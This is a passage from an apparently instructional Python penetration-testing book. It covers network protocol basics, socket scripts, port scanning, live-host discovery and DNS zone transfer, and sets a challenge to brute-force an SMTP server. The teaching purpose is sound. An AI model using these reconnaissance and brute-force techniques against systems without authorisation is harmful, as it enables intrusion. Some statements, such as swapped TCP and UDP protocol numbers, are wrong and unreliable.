2.  (paramiko) is used to connect to FTP and executes commands.

    True/False

3.  (regexp) are special characters that help in specific pattern searches.

    True/False

4.  In Python, we can mix between Unicode strings (str) and 8-bit strings (bytes) instead of regular expressions.

    True/False

5.  (stdout) is for writing a file as it can be used for commands input.

    True/False

# [Programming Challenge](#toc.xhtml_s129a)

You won a penetration testing project. When you scan the external alive hosts, you identify the SMTP server. Create a Python script that can brute force the SMTP server you have found.

# [Answers](#toc.xhtml_s130a)

# [General Questions](#toc.xhtml_s131a)

1.  False
2.  False
3.  False
4.  False

# [Programming Questions](#toc.xhtml_s132a)

1.  True
2.  True
3.  True
4.  False
5.  False

# [CHAPTER 4](#toc.xhtml_c04)

# [Python Services Identifications - Ports and Banner](#toc.xhtml_c04)

In this chapter, we will dig deeper into network communication, as we will learn how ethernet networks operate, how communication takes place, and what the three-way handshake is. This should take us deeper inside IP, TCP and UDP packet headers and enable us to understand every single bit of those headers. We will also understand how wireless communication works through understanding the four-way handshake that wireless networks rely on.

The practical part will start by using Python to uncover different services and collect the banner information for each service. In addition to the way of using the socket library to conduct TCP and UDP scans, we will learn how to identify live hosts within the network and use the socket library to play with DNS.

# [Structure](#toc.xhtml_s133a)

In this chapter, the following topics will be covered:

*   Deeper Inside Systems Communication
*   Ethernet Networks
*   Ethernet Frames Architecture
*   Wireless Networks
*   IP Packet Architecture
*   TCP Packet Header
*   TCP Three-Way Handshake
*   Wireless Four-Way Handshake.
*   Services Uncover by Python
*   Socket Library
*   Python Port Scanner
*   Python Live Host Check
*   Python DNS

# [Objectives](#toc.xhtml_s134a)

By the end of this chapter, you will be able to understand:

*   OSI 7 layers which are essential for any type of connection
*   Ethernet Frames Architecture
*   IP, TCP, UDP Packets Headers and Architecture
*   How 3-way and 4-way handshakes work to perform a full connection

In the practical part, we will start to understand

*   Socket library in Python and purpose of using it
*   How to create server and client script
*   You will be able to create scripts that perform TCP port scans, checking live hosts for the internal and external network through the ping method, and scan for DNS records

# [Deeper Inside Systems Communication](#toc.xhtml_s135a)

When penetration testers conduct a VAPT assessment on any web application or network level, it's very important to identify live services or any running application on the target host. But before knowing how to identify live services, we need to understand how communication occurs between two hosts or servers in the first place.

When two hosts attempt to communicate through an internal network or across the internet, they use something called protocol which is a set of rules that defines the communication method between two hosts. Examples of protocols are TCP, IP, UDP, ARP, DHCP, and FTP.

Every host has a numerical label called an **IP address**, which is the network address. There are two types of IP addresses: a private address that is assigned inside the network (for example, **`192.168.125.1`**) and a public address which is assigned to connect through the internet. Also, every host has a physical address called MAC which is an identifier for each host.

When the hosts connect, they begin to exchange data through something called a **`port`** which is a logical channel that the data goes through. On the other hand, a socket address is a combination between the IP and port for the local node.

The first communication standard ever developed was made by the International Organization of Standardization OSI in 1974\. OSI’s architecture has 7 layers; each layer has its specific function to perform and we are going to read more details about each layer.

The following image shows us the OSI 7 layers and an example of the types of data and applications used in each layer:

![](images/Figure-4.1.jpg)

**Figure 4.1:** OSI 7 Layers

In OSI 7 layers, the communication happened from the top to all way down to the physical layer.

**Layer 7 (Application)**: This is the layer that produces data and that the end-user interacts with. This layer is also called the desktop layer.

For example, web browsers and different applications.

**Layer 6 (Presentation)**: In layer 6, the operating system operates with data. The main functions of this layer are encryption, translation, and compression. In other words, this layer translates data from the application layer to the network format and vice versa. For example, MPEG, ASCII, GIF, and TIFF.

**Layer 5 (Session)**: In this layer, the communication between two devices or applications is coordinated. It terminates conversations and dialogues between applications at each end. For example, NetBios, SQL, RPC, and NFS.

**Layer 4 (Transport**): This layer handles the amount of data sent between end systems, manages the delivery of the packets, and ensures that the sent data is complete. It also checks for data errors and flows control. For example, TCP - UDP.

**Layer 3 (Network)**: This layer is responsible for addressing and routing the data, as it transfers the packets from source to destination. Hence, routers and IP addresses are in this layer. For example, IP, IPX, and DDP.

**Layer 2 (Data Link)**: In this layer, the packets are encoded and decoded into bits that are organized into frames. This layer also ensures hop-to-hop delivery and handles errors of the physical layer, flow control, and frame synchronization.

Datalink is divided into two sub-layers: The **Media Access Control** (**MAC**) layer and the **Logical Link Control** (**LLC**) layer. The MAC layer is responsible for controlling how the computer on the network gains access to data, while the LLC layer is responsible for flow control and error checking. For example, PPP, FDDI, ATM, IEEE 802.5/ 802.2, IEEE 802.3/802.2, HDLC, and Frame Relay.

**Layer 1 (Physical)**: In this layer, bits are transferred across the network either electrically, mechanically, or through radio waves. It covers many media and devices such as cables, receivers, and repeaters.

# [Ethernet Networks](#toc.xhtml_s136a)

Ethernet network is a standard communication protocol that is embedded in both software and hardware. Ethernet is used for building a local area network which is a computer network that interconnects a group of computers and devices. Those computers share information through cables and wires.

There are two types of networks. One is Fast Ethernet which can transfer data from 10 to 100 Mbps. It is based on **Media Access Control** (**MAC**) protocol. The second type is Gigabit Ethernet which can transfer data up to 1000 Mbps.

However, ethernet is mostly used in **Local Area Network** (**LAN**) because it is easy to implement and allows low cost. Ethernet is also used in **Wide Area Network** (**WAN**) which is a combination of many LAN networks geographically separated. **Wireless Local Area Networks** (**WLANs**) is different from ethernet as WLAN uses **radio frequency** (**RF**) technology to transfer data over the air.

# [Ethernet Frames Architecture](#toc.xhtml_s137a)

A frame is used when data travels from host to host. Frames are generated from layer 2 in TCP/IP stack and they communicate through hardware address MAC. Once the frames are generated from layer 2, they pass to layer 1 (physical) to put them into a format for sending.

Every ethernet consists of many elements. The first part of the frame is the header that holds the source and destination MAC address. The middle part of the frame holds the actual data. The frame ends with something called a **Checksum** that verifies the integrity of the data and checks for any data contraption.

The following diagram shows the architecture of frames of TCP Port - UDP Port will be the same:

![](images/Figure-4.2.jpg)

**Figure 4.2:** TCP Architecture Frame

*   **Preamble**: It notifies the system receiving the data that it will start framing and enables synchronization. (Part of frame header).
*   **SFD**: It shows that the next byte will begin with the destination MAC.
*   **Destination** MAC: The MAC of the receiving host.
*   **Source MAC**: The MAC of the sending host.
*   **Type**: It holds the type of protocol inside the frame. For example, IPV4 or IPV6.
*   **Data and Pad**: It holds the actual data being sent. Pad is added to ensure meeting the minimum length requirements which is 46 Bytes (the middle part of the frame).
*   **FCS**: The checksum that detects any corrupted data. (End of the frame).

# [Wireless Networks](#toc.xhtml_s138a)

When we attack wireless networks, we use the same concept of what we apply in the ethernet networks, as the attacker must be in the same range of **Services Set Identifier** (**SSID**) or the wireless name. We use the **Access Points** (**AP**) that are differentiated by Access Point MAC address. Once we successfully attack the access point, we become a part of the network but only within the IP ranges that are identified by the access point. So, let’s understand what layer 2 headers look like.

# [IP Packet Architecture](#toc.xhtml_s139a)

IP is responsible for moving packets around the network. The data is taken from layer 4 (Transport) and divided into packets in layer 3 (Network).

The following diagram shows us the architecture of the IP packet:

![](images/Figure-4.3.jpg)

**Figure 4.3:** Architecture of the IP V4 Packet

*   **Version**: It is related to the protocol version. For example, IPV4.
*   **IHL**: It's the internet header length: the length of the entire IP.
*   **Type of Services**: It consists of two parts: The **Differentiated Services Code Point** (**DSCP**) and the **Explicit Congestion Notification** (**ECN**). It provides information about the network congestion seen in the route.
*   **Total Length**: It's the length of the entire IP packet that includes the IP header and the IP payload.
*   **Identification**: When we send a fragmented IP packet, all of the fragments share the same identification number so they can identify the original IP packet they belong to.
*   **Flags**: Sometimes an IP packet is too large to handle and as required by networks resources, flags can tell if the packet can be fragmented or not. It's always set to '**0**'.
*   **Fragment Offset**: It provides the exact position of the fragment in the original IP Packet.
*   **Time to Live**: To avoid lopping in the network, every packet is sent with a TTL value, which tells the network the number of hops this packet can cross. With every hop, its value decreases by one until the value reaches zero.
*   **Protocol**: It informs the network layer at the destination host which protocol the packet belongs to. For example, the ICMP Protocol number is 1, UDP is 6, and TCP is 17.
*   **Header Checksum**: It is used for the entire header error checking.
*   **Source Address**: 32-bit of the address of the sender of the packet.
*   **Destination Address**: 32-bit of the address of the receiver of the packet.
*   **Options**: It is used when the IHL value is more than 5\. Options may hold values for options like security Time Stamp. It's an optional field.

IPv6 header format is simpler than IPv4 header. So, let’s see the differences between them through the following diagram:

![](images/Figure-4.4.jpg)

**Figure 4.4:** Architecture of the IP V6 Packet

As we can see, the header size of IPV6, just as the source and destination IP, is 128 bits which is much bigger than IPV4\. Fields like length, flags, identification, and so on do not exist in IPV6, as in IPV6 we don't have the **Options** field but we have extension headers. We also have a Hop Limit that indicates the maximum number of routers that the packet can pass.

Let's read and understand the TCP and UDP header format.

# [TCP Packet Header](#toc.xhtml_s140a)

The **Transmission Control Protocol** (**TCP**) is used in the transport layer protocol. It works alongside the IP which provides a reliable transport service among the processes using the network layer that is provided by the IP protocol. TCP also provides a full-duplex connection and uses port numbers on each endpoint to track connections between them. So, let’s take a look at the TCP header format in the following diagram:

![](images/Figure-4.5.jpg)

**Figure 4.5:** TCP Packet Header

The following are the functions of the fields in the TCP packet header:

*   **Source Port**: This field is 16 bits that holds the port address of the data segment sending application.
*   **Destination Port**: This field is also 16 bits but holds the port address of the receiving application.
*   **Sequence Number**: It's a 32-bit field that holds the sequence number. It specifies the first byte of the data in the current message. In case the segments are received out of order, the sequence number is used to reassemble the message at the receiving end.
*   **Acknowledgement Number**: It's a 32-bit field that holds the acknowledgement number. In other words, it shows that the previous bytes have been received successfully.
*   **Header Length**: It's a 4-bit field that indicates the number of 32-bit words in the TCP header, as the header length is variable.
*   **Flags**: There are six flags in the TCP header, which are:
    *   **URG**: Indicates the URGENT pointer that holds valid data.
    *   **ACK**: Indicates that the acknowledgement number is valid.
    *   **PSH**: Indicates that the receiver should pass the data to the application as soon as possible.
    *   **RST**: Resets the connection.
    *   **SYN**: Synchronizes sequence numbers to initiate a connection.
    *   **FIN**: The connection should be terminated.
*   **Windows Size**: This indicates the window size of sending TCP in bytes.
*   **Checksum**: This field indicates the error control that checks if the header was damaged during transfer or not.
*   **Urgent Pointer**: This field is used when the URG flag is set, which means that data needs to reach the receiving process at the earliest.
*   **Options**: Indicates various TCP options.
*   **Data**: This field contains the upper-layer information.

# [UDP Packet Header](#toc.xhtml_s141a)

UDP is limited than TCP because its header is smaller. It’s the simplest way for the transport layer as it takes the data from the network layer, attaches it to the header, and sends it to the user. Unlike TCP, the UDP header size is fixed and does not provide a guarantee to deliver the datagram to the user’s application.

UDP is used by some applications as they require high speed to send data. Some examples of applications that use UDP are **Trivial File Transfer Protocol** (**TFTP**), **Simple Network Management Protocol** (**SNMP**), **Network Time Protocol** (**NTP**), and DHCP.

The following diagram will show us how a UDP header format looks like:

![](images/Figure-4.6.jpg)

**Figure 4.6:** UDP Packet Header

The following are the functions of the fields in a UDP packet header:

*   **Source Port:** It's a 16-bit field that represents the port of the sending application.
*   **Destination Port**: It's a 16-bit field that represents the port of the receiver application.
*   **Length**: It's a 16-bit field that vcombines the UDP Header with the encapsulated data.
*   **Checksum**: It's a 16-bit field that holds a UDP Header, IP Pseudo Header, and encapsulated data.

The rationale behind understanding the TCP and UDP header format is that many attacks rely on the understanding of TCP header. An example is TCP RST attack. Another example is TCP SYN Flooding in which an attacker relies on continuously sending a TCP SYN to every port of the target machine, while the target machine expects the sender to send SYN-ACK as part of a 3-way handshake connection. Let’s read more about the 3-way handshake in the next section.

# [TCP Three-Way Handshake](#toc.xhtml_s142a)

When two hosts attempt to connect, TCP establishes a process called a three-way handshake to start the session. TCP allows one side to start a connection and the other side has the option to accept or reject the connection.

TCP has two types of OPEN connections. One type is Active Open which starts when a client uses TCP to start a connection by sending a TCP SYN message. The other type is Passive Open which starts when a server-side is listening for an active open connection from the clients.

Let’s have a look at how a TCP 3-way handshake looks like through the following diagram:

![](images/Figure-4.7.jpg)

**Figure 4.7:** The 3-Way Handshake diagram

As we can see, the communication is established through these steps:

1.  **Step 1 (SYN)**: When a client attempts to start a communication with a server, it sends a segment **Synchronize Sequence Number** (**SYN**) that informs the server that the client wants to start a communication.
2.  **Step 2 (SYN + ACK)**: The server responds to the client with SYN-ACK. **Acknowledgement** (**AC**K) is sent if it receives SYN from the client
3.  **Step 3 (ACK)**: The client acknowledges the response from the server and then the client and the server establish a successful connection, allowing data to transfer between them.

The following image shows the 3-way handshake connection using Wireshark which is a famous packet analyzer:

![](images/Figure-4.8.jpg)

**Figure 4.8:** The 3-Way Handshake in WireShark

As we can see, the SYN flag has been set.

# [Wireless Four-Way Handshake](#toc.xhtml_s143a)

It's different in wireless communication: when a client attempts to communicate to the **Access Point** (**AP**) it needs to be secure. So, communication occurs within four frames called the 4-way handshake between the client and the AP. This 4-way handshake is applied in 802.1X authentication or when we use a pre-shared key.

Let’s take a look at the next diagram to understand how the 4-way handshake works:

![](images/Figure-4.9.jpg)

**Figure 4.9:** The 4-Way Handshake diagram

Before we disassemble and discuss the four frames, let’s understand some terms that we came across in the preceding diagram:

*   **EAPOL-Key (Extensible Authentication Protocol (EAP) over LAN (EAPoL))**: It’s a network port authentication that is used in IEEE 802.1X.
*   **ANonce**: This is a random number that is generated by the access point.
*   **SNonce**: This is a random number that is generated by the client.
*   **MIC**: This is a message integrity check which is used to verify by the access point if the message is corrupted or modified.
*   **Group Temporal Key (GTK)**: It's used to encrypt the broadcasts and multicasts between the access point and multiple client devices. Also, it's a key that is shared among all client devices.
*   **Pairwise Transit Key (PTK)**: It's a key that is used to encrypt all the uni-cast traffic between the client and the access point.

Now let’s discuss the 4-way handshake and how it works between the client and the server:

*   **Frame 1**: The access point sends EAPOL-Key frame that holds the ANonce for the PTK generation. The client will use that massage to generate the SNonce and derive the PTK.
*   **Frame 2**: The client sends the EAPOL-Key frame which holds the SNonce, RSNE and MIC. The client derives the PTK. The MIC is 1 bit and is confirmed by the access point.
*   **Frame 3**: The access point sends the message 3 EAPOL-Key frame and derives the PTK. The MIC is verified.
*   **Frame 4**: The client sends the fourth frame and the last EAPOL-Key frame to the access point. It notifies the access point if a temporal key is installed; then a secure bit will be set.

# [Services Uncover by Python](#toc.xhtml_s144a)

As penetration testers, security consultants or network administrators, scanning and identifying the open services inside the network is vital. From an offensive perspective, they are trying to detect the vulnerable services and exploit them; while from a defensive perspective, they are trying to detect the unused services that act as a door for criminals and try to disable them.

Next comes the socket concept which is used nearly everywhere. There are many overviews of sockets, therefore, we will read in the next section how to create the socket programming that helps us identify open services inside the network.

# [Socket Library](#toc.xhtml_s145a)

Sockets are used to send messages across the network. We can say it's a bidirectional communications channel. In other words, it's an endpoint for communication between two machines. The socket library provides classes that handle common transport. Sockets can be used over different channels such as UNIX, TCP, UDP, and so on.

Sockets have two main primaries that control the way data is sent. The address family controls the OSI network layer protocol and the socket type controls the transport layer protocol.

Python supports three address families. The most common, AF_INET is used for IPv4 Internet addressing. IPv4 addresses are made up of four octal values separated by dots. For example, 10.1.1.5 and 127.0.0.1\. These values are more commonly referred to as **IP addresses**. Almost all internet networking is done using IP version 4 at this time.

Python supports three address families. The most used are **`AF_INET`** which is used for IPV4. F10.10.1.8, 127.0.0.1.

**`AF_INET6`** is used for IPv6. IPv6 is the newest version of internet protocol but the implementation of IPv6 is still limited.

**`AF_UNIX`** is the address family for the **UNIX domain sockets** (**UDS**). UDS is a communication protocol that is available on POSIX-compliant systems and allows the operating system to pass the data from process to process without going through the network stack.

When we use a socket for **Datagram Protocol** (**UDP**), we use **`SOCK_DGRAM`**; while we use **`SOCK_STREAM`** for **Transmission Control Protocol** (**TCP**). Also, the socket includes functions for **domain name protocol** (**DNS**) whose function is to convert the domain name into IP address.

There are many API socket functions and modules. For example:

*   **`bind()`**: This is a method that binds the address hostname and port number to the socket.
*   **`listen()`**: This is used to start a TCP listener.
*   **`accept()`**: A method used to accept a TCP client connection and wait until connection arrives.
*   **`connect()`**: This is used to actively initiate a TCP connection from the server-side.
*   **`send()`**: This method is used to transmit TCP messages.
*   **`recv()`**: This method is used to receive TCP messages.
*   **`close()`**: This method is used to close the socket.
*   **`socket.gethostname()`**: This method is used to return the host name.

Now let’s practically learn how to create socket scripts to apply different functions. The following script will allow us to convert the domain name to IP address:

![](images/Figure-4.10.jpg)

**Figure 4.10:** Script to convert the domain name to IP

As we can see in the preceding code, we have an import socket module and we set the host variable to the website that we want to obtain its IP address. Finally, we use the **`socket.gethostbyname`** method to return the host name.

Now, let's create a script that can connect to the FTP server through port **`21`** using the socket module:

![](images/Figure-4.11.jpg)

**Figure 4.11:** Script connecting to FTP

As we can see in the preceding code, we imported our socket module, and then we set the socket connection default time-out to two seconds. We can increase the seconds as needed. Afterwards, we set (**`s`**) variable to create a socket object **`socket.socket()`**. In the other line, we mention the IP address and the port we want to connect to, and then we set (**`ans`**) variable to receive data from the socket. Finally, we print our result:

![](images/Figure-4.12.jpg)

**Figure 4.12:** Script execution Connecting to FreeFloat FTP

In the next section, we will create a connectable client and server. First, we will start by creating a simple server using Python in the following code:

![](images/Figure-4.13.jpg)

**Figure 4.13:** Script – Creating a server

As we can see in the preceding code, in line 4, we set the **`server`** variable to create a socket object and specified the socket type to **`socket.SOCK_STREAM`**. The default protocol that was used is TCP.

In line 6, we set the host variable to **`socket.gethostname()`** to return host name. In line 8, we mentioned the port that will be used by the server. In line 10, we called **`server.bind`** which binds the address and port to the socket. In line 12, we used (**`.listen`**) method that sets up and starts TCP listener and set it to 6 which means the queue is up to 6 requests.

In line 14, we used the **`while True`** loop which loops forever and the limitation here is 6 queue. In line 15, we set the **`clientsock`** variable to **`.accept()`** which establishes and accepts connection from the client. In line 16, we print the client’s IP address. In line 18, we printed out a message on the client’s terminal after a successful connection. In line 19, we used text encoding to convert to asci. Finally, we close our socket connection.

Since we have just created our server script, let’s now create the client script that will connect to our server in the following code:

![](images/Figure-4.14.jpg)

**Figure 4.14:** Script – Creating a client to the server we created previously

As we can see in the code above, we imported our socket module, specified the socket type and mentioned the **`socket.gethostname()`** to return hostname and the same port number mentioned in server script. In line 11, we used the **`connect()`** method to connect to the server script. In line 13, we set the **`msg`** variable to receive data. Finally, we close our socket connection.

So, let’s now run our server and client script:

![](images/Figure-4.15.jpg)

**Figure 4.15:** Script – Execution of client to connect to the server

As we can see in the preceding screen, our server is listening to port **`9999`**. Once we run our client script, it will accept our connection and print out the client IP address on the Terminal.

If we need to check our server script by viewing our socket state, we can use **`netstat`** in bash terminal: **`netstate –na | grep “9999”`**. As a result, our server is listening:

![](images/Figure-4.16.jpg)

**Figure 4.16:** Monitor our connection through netstat

As we can see in *[Figure 4.16](#c04.xhtml_fig4_16)*, we execute **`netstat –na | grep “9999”`** and it shows us our local IP is listening to port **`9999`**.

# [Python Port Scanner](#toc.xhtml_s146a)

Socket library provides functions to create a port scanner script that will help penetration testers to conduct inspection phases in secure environments (environments that have restrictions on installing new tools such as NMAP).

Now, we will create a simple port scanner that will scan for open TCP ports:

![](images/Figure-4.17.jpg)

**Figure 4.17:** Script Scan for OPEN TCP Ports

As we can see in the preceding code, to separate flow execution that scans the target host and prints out results on the terminal once open ports were found, we imported socket module and threading. In line 4, we extracted input from the target host user. In line 5, we set **`xx = 1`** as a global variable.

In line 7, we created a function that does the actual work with one input, which is (port). In line 9, we mentioned the socket type which is the default type of TCP protocol. In line 10, we set the connection timeout in seconds. In line 12, we used the (try-except) block to handle any possible error being found in the (`try`) block and being transferred to (**`except`**) block. In line 13, we used the connect method to connect to the target host. In line 15, we printed out the result of open ports. In line 17, we closed the scanning socket.

In line 21, we used the **`for`** loop to scan the range of our chosen ports from **`1`** to **`9000`**. In line 23, we used threading so we can scan the ports and print out the result simultaneously once they are found. Finally, in line 25 we started our threading. When we run our script, the result of open ports will be printed out as in the following screenshot:

![](images/Figure-4.18.jpg)

**Figure 4.18:** Script Execution - Scan for OPEN TCP Ports

As we saw in *[Figure 4.18](#c04.xhtml_fig4_18),* when we run our script, we were able to identify all open ports in our target IP address.

# [Python Live Host Check](#toc.xhtml_s147a)

When penetration testers start an internal network assessment, especially a black-box assessment, the first phase to conduct is to check for any live hosts so that he/she can carry on the trail to find any potential vulnerabilities. Before we create our script that can find live hosts, let’s see some famous tools that are there and can do that.

One of the famous tools is Netdiscover which identifies live hosts using the ARP method and can scan multiple subnets. It also uses both active and passive methods. Command: **`netdiscover -r <range>`**.

![](images/Figure-4.19.jpg)

**Figure 4.19:** Netdiscover tool – Scan for live hosts

There is another tool that the penetration tester uses which is **`fping`**. This tool uses **Internet Control Message Protocol** (**ICMP**) requests to check live hosts. If they reopened to ping ICMP requests, the command will be: **`fping -a -g 192.168.0.0/24`**, as (**`–a`**) is for detecting targets that are alive and (**`-g`**) is for generating a target list from a supplied IP netmask:

![](images/Figure-4.20.jpg)

**Figure 4.20:** The fping tool – Scan for live hosts

Our target is to create a Python script that detects any live nodes inside the network using the ping method. So, we can also add a simple list of IPs that we need to check whether they are live or not. There are many methods that we can apply when we identify live hosts. The following Python script will execute ping commands through the Terminal:

![](images/Figure-4.21.jpg)

**Figure 4.21:** Script - Execute ping commands through the terminal

As we can see in the preceding script, we imported main modules, socket for host communications, OS to be able to read or write files from our disk, and finally **`colorama`** for colored results.

In line 5, we took the list of IPs from the user as input. In line 7, we read the hosts file from the disk. In line 8, we removed new lines and read them as a single string. In line 10, we used the For Loop for **`hostsFile`** which reads our hosts’ file. In line 12, we used the **`os.system()`** to execute our command (**`ping -c 1): 1`** signifies that we only send one packet to the target IPs. In line 13, we used the if condition: in case the host is live, we print **`host is online`**; otherwise, the host is offline.

The following is the result when we execute our script:

![](images/Figure-4.22.jpg)

**Figure 4.22:** Script - Execute ping commands through the terminal

We can modify our script to run existing tools like **`fping`**; all we need is to change the execution command:

![](images/Figure-4.23.jpg)

**Figure 4.23:** fping execution command

There are many methods that we can apply to discoverer live hosts in our network. The first one we learned about is reading the list of IPs and watching their response to our ping requests. The other method we will learn about is to scan the range of IPs as per Netmask, and we scan them in an order like the following code:

![](images/Figure-4.24.jpg)

**Figure 4.24:** Script scans the range of IP’s based on Netmask

We used the **`sh`** module that enables us to write shell scripts in Python; and that gives us good features of Bash (such as **`pinping`** and **`command calling`**). We also used **`Colorama`** for the colored results. In line 4, we used the **`for`** loop to scan a specific IP address range in which we put the last octets (106-112) that need scanning. In line 5, we set the target to the IP address range we want to scan, and we added the last octets as a string which is from 106 to 112.

In line 7, we used the ping method **`-c`** 1 that sends one packet and **`/dev/null`** which writes to **`stderr`** by default. From line 9 until 11, we print out the results whether the target is alive or dead. When we run our code, the result will be as follows:

![](images/Figure-4.25.jpg)

**Figure 4.25:** Script execution scan of the range of IP’s based on Netmask

As we saw in *[Figure 4.25](#c04.xhtml_fig4_25)*, our script was able to identify all live hosts.

# [Python DNS](#toc.xhtml_s148a)

Let's briefly read how DNS works before moving to the technical part where Python scripts that can deal with DNS protocol will be created.

**Domain Name System** (**DNS**) is a protocol that translates domain names (**google.com**) to IP addresses when a user accesses those domains. Simply, the application performs a DNS query against the DNS server, providing the hostname. The DNS server takes the hostname and resolves it to IP address so that the application can connect to it.

The DNS resolver checks if the provided hostname is available in the local cache or not. If not, it approaches many DNS name servers until it receives the IP of the service the user is looking for and returns it to the browser.

There are three types of DNS queries:

1.  **Recursive Query**: Where the DNS client sends a query to a DNS server that provides a name resolution. The DNS resolver responds with its resource records or it cannot be found. The resolver starts with a recursive query which starts from the DNS root server until it finds the authoritative name server which includes the IP address and any information for the requested host name.
2.  **Iterative Query**: Where the DNS query asks the DNS server for the hostname resolution. The DNS server should provide the best answer it has, provided that the DNS resolver has the relevant DNS records in the cache. In case not, it refers the DNS client to the root server or the authoritative name server.
3.  **Non-Recursive Query**: Where DNS resolver immediately returns a DNS record as it's stored on the local cache.

There are many DNS records, however, we are going to discuss the top 10 DNS records. DNS server’s role is to create DNS records that provide information about domains, hostnames, and their IP addresses. The most common user DNS records are:

1.  **Address Mapping Record (A Record)**: It stores the hostname and its corresponding IPv4 address.
2.  **IP Version 6 Address Record (AAAA Record)**: It stores the hostname and its corresponding IPv6 address.
3.  **Canonical Name Record (CNAME Record)**: It refers a domain or sub-domain to another domain, as it allows us to update the A record every time we make a change.
4.  **Mail Exchange Record (MX Record)**: It refers to the SMTP email server for the domain and it is used to route outgoing emails to the email server.
5.  **Name Server Records (NS Record)**: It refers to NS Zone. For example, domain.com, which is delegated to a specific authoritative name server that provides the address of the name server.
6.  **Reverse-lookup Pointer Records (PTR Record)**: It allows the DNS resolver to provide an IP address and receive the host name (reverse DNS lookup).
7.  **A TXT (Text) Record**: It's a human-readable text. TXT records are dynamic and can be used for several purposes.
8.  **An SRV (Service) record**: It refers one domain to another domain name by using a specific destination port. It allows specific services, such as VOIP, to be directed to separate locations.
9.  **Start of Authority Record (SOA)**: It's a record that stores information about the name of the server which provides the data for the zone.
10.  **Zone Transfer**: It’s a primary DNS server that has the main copy of the zone and a secondary DNS server that keeps copies of the zone. Any changes applied to the primary DNS server reflects on the secondary servers.

The primary DNS server sends the changes data zone file to the secondary server using something called AXFR which sends the whole data, while the opposite is IXFR which is the incomplete transfer. Usually, the DNS server allows only trusted IP addresses that are allowed to perform zone transfer, but sometimes, as a part of misconfiguration, an attacker can send an AXFR request to gather information about the zone like names, email addresses, and functionalities of all servers inside the domain. That can occur through commands line like: (dig axfr domain.com @ns1.domain.com).

Python has many libraries to deal with DNS, such as resolving hostnames and zone transfer and support all DNS records types. For example, the following code can perform hostname lookup through socket library:

![](images/Figure-4.26.jpg)

**Figure 4.26:** Script preforms hostname lookup

The following script will gather all used records for any domain we want using the **`dns.resolver`** library:

![](images/Figure-4.27.jpg)

**Figure 4.27:** Script scan for DNS records

We imported **`dns.resolver`** which handles all the DNS queries and records. We also imported **`colorama`** for the colored results. In line 4, we printed an example used on the terminal. In line 5, we took the domain name as input from the user. From lines 6 to 9, we used the query method to gather information about all the existing records for the domain. From lines 10 to 25, we used the **`for`** loop to print out every record in a differently colored result. When we run our DNS records script, as in the following image, it will give us all records types for the domain we have provided:

![](images/Figure-4.28.jpg)

**Figure 4.28:** Script execution scan for DNS records

In the following script, we will learn how to zone transfer from a server and print all stored names:

![](images/Figure-4.29.jpg)

**Figure 4.29:** Script conduct DNS zone transfer

As we see in the preceding code, we used the **`dns.query`** and **`dns.zone`** methods. In lines 4 and 5, we mentioned the domain and the primary server. In line 7, we used **`xfr`** to check zone transfer for both server and the domain and print out the result as text. When we run our script, the result will be as follows:

![](images/Figure-4.30.jpg)

**Figure 4.30:** Script execution conduct DNS Zone Transfer

As we can see in *[Figure 4.30](#c04.xhtml_fig4_30),* our script was able to conduct the DSN zone transfer successfully.

# [Summary](#toc.xhtml_s149a)

In this chapter, we started by reading about how communication works between the client and server, and how the communication works under the OSI 7 layers. Then we were introduced to the ethernet networks, and dug deeper into Ethernet Frames Architecture, clarifying every element inside the frames. Also, we learned about IP, TCP, and UDP Packet Architecture and the differences between them, which led us to learn about the Three-Way Handshake and Four-Way Handshake that are used in wireless networks. Later, we moved on to the practical part; starting from understating the socket library, the way to create port scanner and service banner grabbing and ending with how to identify live hosts inside the network using various methods. Finally, we learned how the DNS works and familiarized ourselves with DNS records types, which allowed us to understand the way a Python script, which can apply for DNS zone transfer and gather all records for any domain of our choice, is created.

In the next chapter, you will learn how to use Nmap through different methods and use our understanding to create a Python script using the Nmap module and adding scanning methods of your choice. Also, we will learn what is Scapy and how to use it to discover live hosts inside internal networks. Besides, you will learn how to create Python scripts to discover live hosts using different methods like (ARP – ICMP – SYN – ACK - UDP), and be able to create scripts that perform traceroute and port scanning using Scapy. By the last part of the next chapter, you will understand more information about ICMP & ARP packet headers, which will give you a lead in the practical part which is creating and building a custom packet (such as hiding data inside ICMP packet and conducting ARP poisoning attack using Scapy).

# [Multiple Choice Questions](#toc.xhtml_s150a)

# [General Questions](#toc.xhtml_s151a)

1.  Layer 6 (Presentation): the layer which produces data and the one with which the end-user interacts. True/False
2.  In Ethernet Frames Architecture, (Type) tells that the next byte will begin with Destination MAC. True/False
3.  FIN Flag: Means reset the connection. True/False
4.  (Group Temporal Key) (GTK): This is used to encrypt all broadcasts and multicasts between the access point and multiple client devices. True/False
5.  (NS Record) refers a domain or sub-domain to another domain. True/False

# [Programming Questions](#toc.xhtml_s152a)

1.  socket.gethostname() it's function is returning the host-name. True/False
2.  socket.SOCK_STREAM is the default protocol for UDP. True/False
3.  sh module gives the ability to write shell scripts in Python. True/False
4.  dns.resolver allows us to apply for zone transfer. True/False

# [A Programming Challenge](#toc.xhtml_s153a)

Create a Python script that can gather all DNS records for any domain along with checking for zone transfer and PTR records.

# [Answer](#toc.xhtml_s154a)

# [General Questions](#toc.xhtml_s155a)

1.  False
2.  False
3.  False
4.  True
5.  False

# [Programming Questions](#toc.xhtml_s156a)

1.  True
2.  False
3.  True
4.  False

# [CHAPTER 5](#toc.xhtml_c05)

# [Python Network Modules and Nmap](#toc.xhtml_c05)

In the previous chapter, we learned how to create a port scanner, identify banner grabbing, and discover live hosts using the socket library. In this chapter, we will learn how to use Nmap and how to create an advanced port scanner, perform advanced network reconnaissance using a Python module such as Scapy and Nmap library, and how to build a packet from scratch using Scapy.

# [Structure](#toc.xhtml_s157a)

In this chapter, the following topics will be covered:

*   Nmap SYN scan method
*   Nmap ACK scan method
*   Nmap UDP scan method
*   Understanding Scapy
*   Network discovery with Scapy
*   TCP SYN–ACK Ping methods
*   ARP Ping method
*   Scapy UDP Ping
*   Scapy Traceroute
*   Scapy port scanner
    *   ICMP packet header
    *   ARP packet header
    *   Hiding data inside ICMP packet
    *   Scapy ARP Poisoning

# [Objectives](#toc.xhtml_s158a)

1.  By the end of the first part of this chapter, you will learn how to use Nmap through different methods and how to create a Python script using the Nmap module-adding methods of your choice.
2.  By the end of the second part of this chapter, you will understand what is Scapy and how to use it to discover live hosts inside internal networks.
3.  You will learn how to create Python scripts to discover live hosts using different methods such as (ARP–ICMP–SYN–ACK-UDP) and to create scripts that perform Traceroute and port scanning using Scapy.
